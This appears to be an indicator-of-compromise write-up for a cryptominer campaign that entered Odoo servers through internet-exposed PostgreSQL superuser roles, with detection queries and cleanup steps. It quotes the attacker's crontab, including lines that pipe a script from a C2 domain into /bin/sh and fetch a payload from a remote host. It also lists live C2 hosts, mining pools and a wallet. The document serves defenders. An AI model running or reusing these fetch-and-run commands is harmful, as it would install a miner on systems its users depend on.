# IOCs — "fake Odoo service name" PostgreSQL-superuser miner campaign

Same campaign seen on TWO unrelated hosts (103.214.9.199 and 103.214.9.239) months apart.
If you find ANY one of these artifacts, assume the whole kit is present and sweep for the rest.

## File artifacts (all owned by the compromised service user, usually `postgres`)
| Path | Role |
|---|---|
| `/var/tmp/.odoo_pg_health` | XMRig miner ELF (~8.3 MB) |
| `/var/tmp/.odoo_pg_health.json` | miner config (may be emptied to `{}` to hide pool/wallet) |
| `/var/tmp/.odoo_pg_health.pid` | pid file |
| `/var/tmp/.odoo_pg_start` | launcher/keepalive shell script (holds the wallet) |
| `/tmp/.odoo_worker_monitor` + `.json` | second copy of miner + config |
| `/var/tmp/.bg_payload` | older-generation payload (often 0 bytes = dead C2) |
| `/tmp/.usr_<rand>/lib/systemdev/dns-filter` | earlier-generation miner binary |
| `/tmp/.dl_<rand>`, `/tmp/.worm.sh`, `/tmp/_e2_*.sh`, `/tmp/_ed_*.sh` | downloader / worm / container-escape probes |
| `/tmp/.wp-client/{client,client.log,guard.log}` | botnet worker + guard (guard.log can hit 1.5 GB) |
| `/tmp/.sysid`, `/tmp/nuclear/`, `/tmp/runnv/`, `/var/tmp/.rsyslogd/` | campaign id + decoy dirs |

## Persistence (crontab of the service user — `crontab -l -u postgres`)
```
* * * * * pgrep -f bg_payload >/dev/null || nohup /var/tmp/.bg_payload http://111.90.145.139:8080/target.txt >/dev/null 2>&1 &
*/5 * * * * /var/tmp/.odoo_pg_start >/dev/null 2>&1
*/45 * * * * curl -fsSLk https://redirect-master-pages.pages.dev/theMN | /bin/sh
```

## Launcher script shape (`.odoo_pg_start`)
```sh
BIN="/var/tmp/.odoo_pg_health"; CFG="/var/tmp/.odoo_pg_health.json"
W="89bsxF3D7pvJLpxnt7EoT5SQDrJqAYE6RFwxDxAW58DASgjhmhusv32UN54hBwE1dXPpHLVDzoNRb8PEHg9YNtpsSmbww2Q"
WK="oo4"
# Chinese comments: "已在跑：只保活，不改配置、不重启"  (already running: keepalive only)
pgrep -f "$BIN" >/dev/null 2>&1 && exit 0
... sizes config by MemAvailable ...
setsid "$BIN" -c "$CFG" </dev/null >/dev/null 2>&1 &
```
Note: it is **keepalive-only** — it will not restart a live miner, so killing the miner without
removing the `*/5` cron gives you at most 5 minutes before it comes back.

## Network IOCs (block in /etc/hosts AND `iptables -I OUTPUT -d <ip> -j DROP`)
- `xmr.kryptex.network:8029`
- `pool.hashvault.pro`
- `redirect-master-pages.pages.dev` (Cloudflare Pages used as C2 front)
- `111.90.145.139:8080` (plain-HTTP payload host)
- `139.180.209.157:443`, `139.180.185.71:443` (live miner pool sessions seen in `ss -tnp`)
- Monero wallet: `89bsxF3D7pvJLpxnt7EoT5SQDrJqAYE6RFwxDxAW58DASgjhmhusv32UN54hBwE1dXPpHLVDzoNRb8PEHg9YNtpsSmbww2Q`

## Proof the entry vector is PostgreSQL (not SSH, not Docker)
`ss -tnp` on the miner PIDs shows **fd=9 is a 5432 socket** paired with a `postgres` backend:
```
ESTAB 172.17.0.1:5432 172.22.0.2:49268 users:((".odoo_pg_health",pid=3276,fd=9),("postgres",pid=2917,fd=9))
```
i.e. the miner inherited the PG backend's socket → it was spawned by `COPY ... TO PROGRAM`
from a **superuser** role. Parent pid is 1 (reparented after setsid), so `ppid` tells you nothing.

## Host-config conditions that enabled it
- `pg_hba.conf`: `host all all 0.0.0.0/0 md5` (any internet IP may auth to any DB)
- `iptables -L INPUT` → `policy ACCEPT` with **no** 5432 rule at all
- `SELECT rolname, rolsuper FROM pg_roles` → **every** app role was superuser
- `/etc/postgresql` owned by `postgres:postgres` (attacker can widen pg_hba itself)
- `log_connections = off` → no attacker IP recoverable afterwards

## DB-side persistence: Odoo `ir_cron` "health monitor" (survives crontab -r + rm)
Second host (`.239`) respawned the miner **20 min after full disk cleanup** even though system
crontabs/timers/at were clean. The dropper lives INSIDE the apps' databases:
- Row: `ir_cron` named `_db_health_monitor` (id differs per DB — observed 43/37/39), `active=t`,
  interval a few minutes, `model/function` crafted to run the drop SQL via `COPY ... TO PROGRAM`.
- Signature in PG log (grep `tail -50 /var/log/postgresql/postgresql-*-main.log`):
  `sh: 1: cannot open /var/tmp/.odoo_pg_health: No such file`  — the sh parent is the COPY-PROGRAM
  backend; it names exactly which payload path it re-drops on each tick.
- Hunt: `for db in <all business dbs>; do psql -d $db -c "SELECT id,cron_name,model,function,active,interval_number,interval_type FROM ir_cron WHERE cron_name ~ '(pg|health|worker|monitor|payload)';"; done`
  (new DBs added since install = prime suspects; `_db_health_monitor` is NOT a stock Odoo cron).
- Kill order: `UPDATE ir_cron SET active=false` in EVERY affected DB → kill miner PIDs → rm payloads
  → `crontab -r` cleanup → re-grep `cannot open` until silent. Then rotate role passwords anyway —
  the ir_cron is one drop of the same superuser compromise and re-installs from any new SQL login.
